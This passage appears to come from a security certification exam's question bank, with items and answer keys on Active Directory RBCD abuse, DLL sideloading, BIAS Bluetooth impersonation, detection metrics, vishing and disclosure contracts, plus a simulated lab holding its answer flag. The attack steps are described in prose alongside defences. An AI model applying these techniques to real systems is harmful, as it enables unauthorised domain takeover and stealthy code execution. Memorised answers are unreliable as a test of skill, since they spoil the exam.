        "Kastellan foothold facts:\n- you can WRITE the SRV-APP-04$ computer object's msDS-AllowedToActToOtherAccount attribute\n- MachineAccountQuota is still the default 10, so you created your own machine account OPD-HELPER$\n- no Domain Admin anywhere in reach, no delegation rights granted to you\n\nWhat is the working path to 'administrator' on SRV-APP-04?",
      options: [
        "RBCD: add OPD-HELPER$ (its SID) to SRV-APP-04$'s msDS-AllowedToActToOtherAccount, then run S4U2Self + S4U2Proxy AS OPD-HELPER$ — impersonating 'administrator' against SRV-APP-04's SPNs (e.g. cifs/srv-app-04.kastellan.test) — and present the resulting service ticket. The delegation trust flows from the attribute you can write, so no DA and no flag on your account is required.",
        "Escalate to Domain Admin first — constrained delegation requires the TRUSTED_FOR_DELEGATION flag, and only Domain Admins can grant it, so the attribute write alone is useless.",
        "There is no path: S4U requires the TARGET to trust you, and creating machine accounts does not grant any delegation.",
        "Overwrite SRV-APP-04$'s SPN with one you control, then kerberoast its account offline like any service user.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Resource-based constrained delegation inverts the trust direction: the RESOURCE (SRV-APP-04$) names who may delegate TO it, via exactly the attribute you can write — so planting your own machine account there and running S4U2Self/S4U2Proxy as that account mints a service ticket for any user to the resource. The default MachineAccountQuota (10) is what lets any domain user create that machine account in the first place, making the pair a classic misconfiguration chain. Defenses: quota to zero, write-protect msDS-AllowedToActToOtherAccount, and alert on changes to it.",
      },
    },
    // ---- Q91 DLL sideloading proxy ----
    {
      idx: 91,
      type: "mcq",
      domain: "Binary & RE",
      points: 10,
      prompt:
        "Field tradecraft review. You place a payload next to a signed vendor binary:\n\nC:\\Apps\\VendorUpd\\vendor-upd.exe   (signed: Kastellan Software AG — signature valid)\nC:\\Apps\\VendorUpd\\version.dll        (yours: forwards exports to System32\\version.dll, payload in DllMain)\n\nProcmon shows vendor-upd.exe loading YOUR version.dll from its own directory. What is this, and why is it stealthy?",
      options: [
        "DLL search-order hijacking (sideloading, T1574.002): the application directory wins the loader's search order before System32, export forwarding keeps every legitimate call working, the vendor binary stays byte-identical and signature-valid, and the payload executes inside the trusted signed process — defeating allowlists that trust the vendor binary.",
        "Remote DLL injection — your payload uses CreateRemoteThread to load version.dll into the running vendor process from outside.",
        "The vendor binary was modified to import your DLL, which invalidates its Authenticode signature, but Windows loads it anyway because the loader ignores signatures.",
        "DLL preloading against Windows itself — you exploited the loader's SYSTEM32-before-application-directory ordering.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The whole trick is that nothing about the signed binary changes: Windows' search order tries the application directory first for non-KnownDLLs like version.dll, so dropping a forwarding proxy next to the executable is enough to get code into its process. Export forwarding is what makes it operationally invisible — the app keeps working, so nobody notices the hijack — while the attacker's DllMain runs with the binary's privileges under its reputation. Defense is a mismatch hunt: flag signed processes loading DLLs from user-writable directories, and prefer KnownDLLs / SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_SYSTEM32) in your own software.",
      },
    },
    // ---- Q92 purple exercise metrics ----
    {
      idx: 92,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "Run 14's timeline from the purple exercise report:\n\n09:02  atomic test begins on WKS-22 (T1003.001)\n09:11  detection alert fires in the SIEM\n09:34  analyst acknowledges and begins triage\n09:43  containment complete\n\nWhich metric does the program own as this run's actionable gap, and why?",
      options: [
        "MTTA — 23 minutes from alert to acknowledgement dominates the healthy 9-minute MTTD and the 9-minute triage-to-containment span, so the investable gap is alert routing, paging and triage staffing; MTTR (41 minutes end-to-end) is the executive KPI that subsumes all three.",
        "MTTD — the only metric that matters, because prevention is always cheaper than response.",
        "Technique count — the run exercised a single technique, so the program should maximize the number of techniques per exercise before measuring anything.",
        "Alert volume — 41 minutes of dwell implies the SIEM produced too few alerts for the analyst to act on.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Decompose the timeline: detection took 9 minutes (healthy for a fresh rule), acknowledgement took 23 (the outlier), and triage-to-containment another 9 (healthy). The response chain is only as strong as its slowest link, and this run's slowest link is the human loop between alert and attention — a staffing, routing and paging problem, not a detection-engineering one. MTTD/MTTA/MTTR as a triple is what turns purple runs from pass/fail theater into an investment thesis; coverage counts (option 3) measure breadth but not the operational readiness this timeline exposes.",
      },
    },
    // ---- Q93 lateral movement correlation ----
    {
      idx: 93,
      type: "mcq",
      domain: "Defensive Ops",
      points: 10,
      prompt:
        "Hunt evidence from two hosts:\n\nWKS-22 (source):     EID 4648 — explicit-credentials logon, user svc_backup, target SRV-DB-01\nSRV-DB-01 (target):  EID 4624 type 3 — svc_backup from WKS-22, logon process NtLmSsp via WmiPrvSE.exe\n                     EID 5140 — \\\\*\\IPC$ share accessed by svc_backup\n                     EID 7045 — service 'SysUpd' installed\n\nWhat is the minimal high-signal detection here?",
      options: [
        "The cross-host triple — a 4648 (explicit credentials) on the source feeding a type-3 4624 on a server that account rarely touches, followed by remote artifact creation from that same session (IPC$ access, service install) — each event alone is ambiguous; the correlated chain is the detection, which is why both endpoints' logs must land in one queryable view.",
        "Any single type-3 4624 on a server is conclusive, because interactive logons never occur legitimately on member servers.",
        "EID 4648 on a workstation always indicates credential dumping — it fires only when dump tools are used.",
        "EID 7045 alone is the strongest signal, since service installs never happen during routine administration.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "Individually each event has a legitimate explanation — admins use runas (4648), network logons are constant, and service installs happen at patch time — but the SEQUENCE with a rare destination and a follow-on service install is the WMI lateral-movement chain (the WmiPrvSE logon process gives it away). That is a detection-engineering argument about correlation, and an infrastructure argument: without centralized logs from both endpoints in one view, the pattern is invisible by construction. The wrong options each over-claim a single event, which is exactly the false-positive problem that gets detections disabled.",
      },
    },
    // ---- Q94 simulation program metrics ----
    {
      idx: 94,
      type: "mcq",
      domain: "Social Engineering",
      points: 10,
      prompt:
        "Quarterly phishing-simulation readout for the executive sponsor:\n\n1,500 delivered · 12% unique clicks · 71% reported via the report button · median time-to-report 6 minutes · 3% submitted credentials on the lookalike page\n\nWhich number is the resilience KPI the program should optimize, and why?",
      options: [
        "Report rate, tracked with time-to-report — it measures the human sensor network: reports arrived in minutes, which is what feeds detection and takedown during a REAL campaign, and the residual populations (3% submitters, non-reporters) identify who needs targeted training. Click rate alone is a blame metric that will never reach zero.",
        "Unique click rate — the program should drive it to zero, because reporting is a nice-to-have that merely duplicates the mail gateway's own detections.",
        "Delivery volume — larger sends produce statistically stronger numbers and impress sponsors more.",
        "Training completion rate — it is the only metric that tracks capability instead of behavior.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "A mature simulation program measures what a real incident needs: humans who detect and report faster than an attacker can monetize access. 71% reporting at a 6-minute median is a containment capability — during a real campaign those reports are the SOC's earliest telemetry — while clicks measure susceptibility that no training drives to zero (and chasing it breeds reporting hostility and alert fatigue). The 3% credential-submission figure is the precision-training target: it names the population whose next click is a breach. Executives get this framing instantly when you call the reporters what they are: sensors.",
      },
    },
    // ---- Q95 PRACTICAL: closeout risk register ----
    {
      idx: 95,
      type: "practical",
      domain: "Leadership & GRC",
      points: 30,
      prompt: "PRACTICAL LAB — GRC lane: QA the closeout package and recover the debrief sign-off token.",
      practical: {
        brief:
          "You are closing out the Kastellan engagement as the lead. The technical lanes are done; the executive debrief package needs QA before the session. On the closeout box you have the findings draft, the evidence index and the QA checklist. The client's risk-acceptance register is root-only per the engagement contract, and the debrief sign-off token you must present lives in it.",
        task:
          "QA the findings draft against the evidence index and the checklist per the SOP, then recover the debrief sign-off token from the root-only acceptance register.",
        format: "rtd{snake_case_words}",
        env: {
          host: "grc-ops-01",
          user: "lead",
          os: "linux",
          motd: "Kastellan closeout — report QA (simulated)",
          files: {
            "/home/lead/closeout/qa-checklist.md":
              "CLOSEOUT QA CHECKLIST (engagement lead):\n" +
              "1. Every finding must cite an evidence-index entry (E-1xx) that actually contains it.\n" +
              "2. Severity must match the demonstrated impact (CVSS + asset criticality).\n" +
              "3. Cross-check the client's risk decisions before the debrief — the acceptance register is\n" +
              "   root-only per contract: sudo cat /opt/closeout/acceptance.md\n" +
              "4. Record the debrief sign-off token in the session log.",
            "/home/lead/closeout/findings-draft.md":
              "FINDINGS DRAFT (v0.9):\n" +
              "F-01 NTLM relay to AD CS (ESC8)        CRITICAL   evidence E-101, E-104\n" +
              "F-02 Guest WPA2 PSK cracked            HIGH       evidence E-112\n" +
              "F-03 Exposed render API (SSTI)         CRITICAL   evidence E-105\n" +
              "F-04 CI token over-permissioned        HIGH       evidence E-108\n" +
              "F-05 Helpdesk vishing MFA takeover     MEDIUM     evidence E-115\n" +
              "F-06 Pretext registry process gap      MEDIUM     (no evidence index entry)\n" +
              "\n" +
              "open QA items: F-05 severity review pending (full MFA takeover was\n" +
              "demonstrated, not attempted); F-06 evidence citation missing.",
            "/home/lead/closeout/evidence-index.md":
              "EVIDENCE INDEX (engagement evidence pack):\n" +
              "E-101 ESC8 relay chain capture (coerced auth to listener)\n" +
              "E-104 issued machine-certificate export (redacted)\n" +
              "E-105 render API {{7*7}} probe + banner-secret transcript\n" +
              "E-108 CI run log with token scope dump\n" +
              "E-112 WPA handshake capture + aircrack output\n" +
              "E-115 service-desk call transcript + ticket SD-9921 + mailbox-rule screenshot\n" +
              "      (demonstrates complete MFA enrollment takeover)\n" +
              "E-119 RoE addendum (soceng send windows)",
            "/home/lead/closeout/roe-exit.md":
              "RoE EXIT CLAUSES (contract excerpt):\n" +
              "- evidence retains chain of custody; the client owns all findings\n" +
              "- the debrief requires the acceptance register's sign-off token\n" +
              "- every risk acceptance must be documented (owner + window)",
            "/home/lead/closeout/debrief-agenda.md":
              "debrief agenda (executive session):\n" +
              "1. cross-lane attack narrative\n" +
              "2. findings F-01..F-06 with client decisions\n" +
              "3. risk-acceptance walk-through\n" +
              "4. remediation roadmap + owners",
            "/home/lead/.bash_history":
              "cd /home/lead/closeout\n" +
              "cat qa-checklist.md findings-draft.md evidence-index.md\n" +
              "# next: F-05 severity, F-06 citation, then the acceptance register",
          },
          commands: {
            "sudo cat /opt/closeout/acceptance.md":
              "CLIENT ACCEPTANCE REGISTER — Kastellan (contract-controlled)\n" +
              "F-01 remediation owned by Identity Eng — 30-day window\n" +
              "F-02 accepted with exception (guest-network rebuild lands Q4) —\n" +
              "     90-day waiver, owner: Network Ops\n" +
              "F-03 remediated (render API allowlisted) — verified\n" +
              "F-04 remediation owned by Platform Eng — 14-day window\n" +
              "F-05 severity AGREED CRITICAL after review (MFA takeover) —\n" +
              "     SOC owns the callback-verification fix\n" +
              "F-06 accepted with exception (registry process change in Q3) —\n" +
              "     90-day waiver, owner: SOC Manager\n" +
              "DEBRIEF SIGN-OFF TOKEN: rtd{risk_register_signoff}",
          },
        },
      },
      answer: {
        type: "input", accepted: ["rtd{risk_register_signoff}"],
        explain:
          "The QA work is the lesson: F-06 fails checklist item 1 (no evidence citation — it must reference E-119's process trail or be cut), and F-05 fails item 2 as drafted (E-115 demonstrates a complete MFA enrollment takeover, which is CRITICAL impact, not MEDIUM — the client's register confirms the severity was renegotiated upward). With the package reconciled, the root-only acceptance register supplies each finding's disposition (remediated / owned / accepted-with-exception) and the sign-off token the debrief requires. This is the GRC discipline the exam keeps circling: technical findings only become risk decisions when severity, evidence and acceptance line up on the record.",
      },
    },
    // ---- Q96 Bluetooth BIAS ----
    {
      idx: 96,
      type: "mcq",
      domain: "Wireless & Physical",
      points: 10,
      prompt:
        "From the vehicle-fleet physical test, the btsnoop capture shows a Bluetooth Classic sequence that should not be possible:\n\n< ACL connection — attacker claims the bonded identity 'Fleet-Headset'\n< Role switch (master→slave) accepted, no challenge\n< Legacy authentication completed (one-way)\n< Encryption enabled with the existing link key material\n\nNo pairing prompt ever appeared on the head unit. What class of attack is this?",
      options: [
        "BIAS (Bluetooth Impersonation AttackS, CVE-2020-10135) — the BR/EDR spec does not enforce mutual re-authentication across the role-switch/legacy authentication sequence, so a radio-adjacent attacker impersonates a previously bonded device and completes the connection without ever knowing the link key; mitigations are vendor firmware patches, revoking the bond and re-pairing, and treating 'no prompt' as a design defect.",
        "BlueBorne — a remote-code-execution attack over L2CAP that requires overflowing a stack buffer, not a role switch.",
        "A link-key brute force — the attacker derived the stored key offline first, which the capture would show as a long run of failed authentication attempts.",
        "Bluejacking — unsolicited OBEX vCard pushes that merely annoy the user and cannot enable an encrypted link.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "BIAS exploits a specification flaw, not an implementation bug: after pairing, Bluetooth's legacy authentication could be satisfied without the peer proving it still holds the link key, and the unauthenticated role switch lets the attacker position itself to exploit that gap — impersonating a bonded device with nothing but radio proximity. No prompt fires precisely because the stack believes the peer is already trusted. The fixes are unglamorous: firmware patches from each vendor (the flaw was near-universal), un-bonding suspect devices, and designing head units so that security-sensitive actions require fresh, visible confirmation even for 'known' devices.",
      },
    },
    // ---- Q97 browser security headers ----
    {
      idx: 97,
      type: "multi",
      domain: "Web Exploitation",
      points: 10,
      prompt:
        "The client's new CTO wants a fact-check of the security-header advice their CDN vendor gave. Which THREE statements are accurate?",
      options: [
        "A nonce-based Content-Security-Policy mitigates injected script execution by allowing only server-generated nonces to run — an injected inline payload without the per-response nonce stays inert.",
        "Strict-Transport-Security forces HTTPS on SUBSEQUENT visits for the max-age window — it cannot protect the very first connection or a user who manually types an http:// URL on a fresh profile.",
        "X-Frame-Options: DENY (or CSP frame-ancestors 'none') prevents that page from being framed, which defangs classic clickjacking for the response carrying it.",
        "X-XSS-Protection remains a robust modern defense against reflected XSS, and every deployment should keep it enabled.",
        "SameSite=Lax cookies eliminate all CSRF, including state-changing GET requests triggered by top-level navigation.",
      ],
      answer: {
        type: 'multi', idxs: [0, 1, 2],
        explain:
          "The three correct statements each carry the nuance the vendor pitch drops: CSP nonces neutralize injected inline script but demand a per-response nonce (caching them breaks the guarantee); HSTS is memory on the client that cannot precede the first clean visit (that is what HSTS preload lists are for); and frame-ancestors/XFO stop framing for the responses that carry them, not for the site as a whole. X-XSS-Protection is the classic zombie header — the auditor it powered is removed from modern browsers and its old behavior introduced its own injection bugs — and SameSite=Lax deliberately sends the cookie on top-level GET navigations, so a state-changing GET remains a CSRF surface.",
      },
    },
    // ---- Q98 third-party 0day disclosure rights ----
    {
      idx: 98,
      type: "mcq",
      domain: "Leadership & GRC",
      points: 10,
      prompt:
        "Contract clause (your MSA, redacted):\n\n'All findings arising from the Engagement, including vulnerabilities in third-party software observed in the Client environment, are the confidential property of the Client. Contractor shall not disclose any Finding to a third party without the Client's prior written consent.'\n\nDuring the engagement you discover a pre-auth RCE in a third-party PDF-rendering library the client ships in its product. What is the compliant path?",
      options: [
        "The finding is client property: brief the client immediately, recommend coordinated disclosure to the library vendor, and obtain the client's written consent before any vendor contact or publication, agreeing an embargo/CVD timeline together — unilaterally starting your own 90-day clock would breach the confidentiality term even though coordinated disclosure is the community norm.",
        "You own the research — responsible-disclosure norms grant you an automatic right to publish after 90 days regardless of the contract.",
        "Immediate full disclosure is required — a pre-auth RCE in a widely shipped library is an imminent public danger that overrides contract terms.",
        "File it with the national CERT and let them coordinate — once filed, disclosure passes out of both your hands and no client consent is needed.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "The contract decides who may disclose, and this one vests the finding in the client — so your obligation is speed to the CLIENT, not to the world: brief them, give them the exploitability detail they need to decide, and pursue coordinated disclosure under their written consent with an agreed timeline. The 'researcher's automatic 90 days' instinct describes independent research, not paid engagement work product; immediate full disclosure burns the client's patch runway; and delegating to a CERT still discloses a confidential finding to a third party without consent. Good MSAs pre-negotiate the CVD path for third-party findings — raise it at contract time, not at finding time.",
      },
    },
    // ---- Q99 SCENARIO: service-desk vishing transcript ----
    {
      idx: 99,
      type: "scenario",
      domain: "Social Engineering",
      points: 20,
      prompt: "HANDS-ON — Name the control the service desk skipped.",
      scenario: {
        brief:
          "The morning after the report below, an attacker held a session as the CFO for 40 minutes. You have the call transcript, the ticket the desk closed, and the IR context note. Identify the standard verification control that would have stopped the attack cold.",
        artifacts: [
          {
            name: "service-desk call transcript (08:44, 11 minutes)",
            body:
              "Agent:  \"IT service desk, this is Dana.\"\n" +
              "Caller: \"Hi — Elena Voss, CFO. I'm locked out before the board call, I need my MFA\n" +
              "         reset RIGHT NOW or the merger slides don't go out.\"\n" +
              "Caller provides: employee ID 4471, cost center, mother's maiden name,\n" +
              "                 last four of the corporate card.\n" +
              "Agent:  \"Details match — you're verified. I'll clear the MFA enrollment now; check\n" +
              "         your phone for the new QR.\"\n" +
              "Caller: \"Perfect, enrolled. You're a lifesaver.\"\n" +
              "(agent satisfaction note: 'high-pressure caller — glad I could help quickly')",
          },
          {
            name: "ticket SD-9921 (closed)",
            body:
              "requester: E.VOSS\n" +
              "type:      MFA enrollment reset\n" +
              "verification method: KBA (static: employee ID + personal facts)\n" +
              "outcome:   completed, new authenticator enrolled at 08:52\n" +
              "status:    closed — resolved",
          },
          {
            name: "IR context note (post-incident)",
            body:
              "- E.Voss was traveling, phone off, 08:30–09:30 (no board call on her calendar)\n" +
              "- every fact the caller supplied appears in the 2023 broker-dump breach\n" +
              "  notification on file for E.Voss\n" +
              "- sign-in at 08:52 from an anonymized egress; mailbox forwarding rule created 08:55\n" +
              "- the desk's hardening standard (adopted after last year's vishing test, not yet\n" +
              "  in the runbook) requires resetting the verification to the channel, not the facts",
          },
        ],
        task:
          "Name the standard anti-vishing verification control the desk should have applied for a credential/MFA reset.",
        format: "Control name (short phrase).",
      },
      answer: {
        type: "input", accepted: ["callback verification", "callback", "call the number on file", "out-of-band callback"],
        explain:
          "Every fact the desk 'verified' against was static, breached, and therefore attacker-owned — knowledge-based verification cannot distinguish the CFO from someone who read the CFO's dump record. The control that survives breached static data is channel verification: end the call and dial the number on file (or verify via an independent channel like a manager code word delivered out-of-band), so the attacker must control the CFO's actual phone, not her biography. The transcript even documents the two tells the desk was trained to catch — manufactured urgency and the authority card — and the fix for the gap is procedural: put the post-test hardening standard INTO the runbook, and make the reset un-completable without the logged callback.",
      },
    },
    // ---- Q100 threat-informed coverage gap ----
    {
      idx: 100,
      type: "mcq",
      domain: "Purple Ops",
      points: 10,
      prompt:
        "Closing the quarter-long purple program, the coverage matrix for the client's identity-centric estate shows:\n\nInitial Access (phishing T1566.x):        5/5 detections validated\nCredential Access (T1003.x):              4/5 validated\nCloud identity persistence (T1098.x):     0/3 validated\nExecution (malicious file T1204.x):       4/4 validated\n\nContext: 60% of the estate runs on AWS, this year's sector threat intel is dominated by identity-provider and IAM abuse, and last quarter's real incident was a leaked CI key. Where does the next detection dollar go?",
      options: [
        "The unvalidated cloud-identity persistence analytics (T1098.x) — threat-informed prioritization weights gaps by the organization's actual footprint and adversary behavior, so an untested, high-likelihood path (CreateAccessKey-style persistence on the same IAM telemetry that produced the real incident) beats adding depth to stages that already detect well.",
        "Even, alphabetical coverage across the ATT&CK matrix — coverage work should proceed technique-by-technique in order, not weighted by risk.",
        "The one missing Credential Access sub-technique, because a matrix should be completed column by column before moving to another tactic.",
        "Endpoint execution analytics — the 4/4 is mature, and mature areas deserve continued investment to reach full depth.",
      ],
      answer: {
        type: "mcq", idx: 0,
        explain:
          "A coverage matrix is a budget document, not a checklist: the value of closing a gap is the likelihood the adversary walks that path times the damage when they do. Here the threat model (identity-centric, AWS-heavy, prior incident via leaked key) points squarely at T1098-class persistence — additional account keys, roles and service principals — which currently has zero validated detection, meaning a real attacker's persistence would be invisible. Completeness-driven ordering (alphabetical or column-by-column) spends dollars uniformly regardless of risk, and deepening a 4/4 area optimizes comfort, not coverage. The exam's closing lesson: purple programs earn their budget by arguing from the threat model, not the matrix shape.",
      },
    },
  ],
};
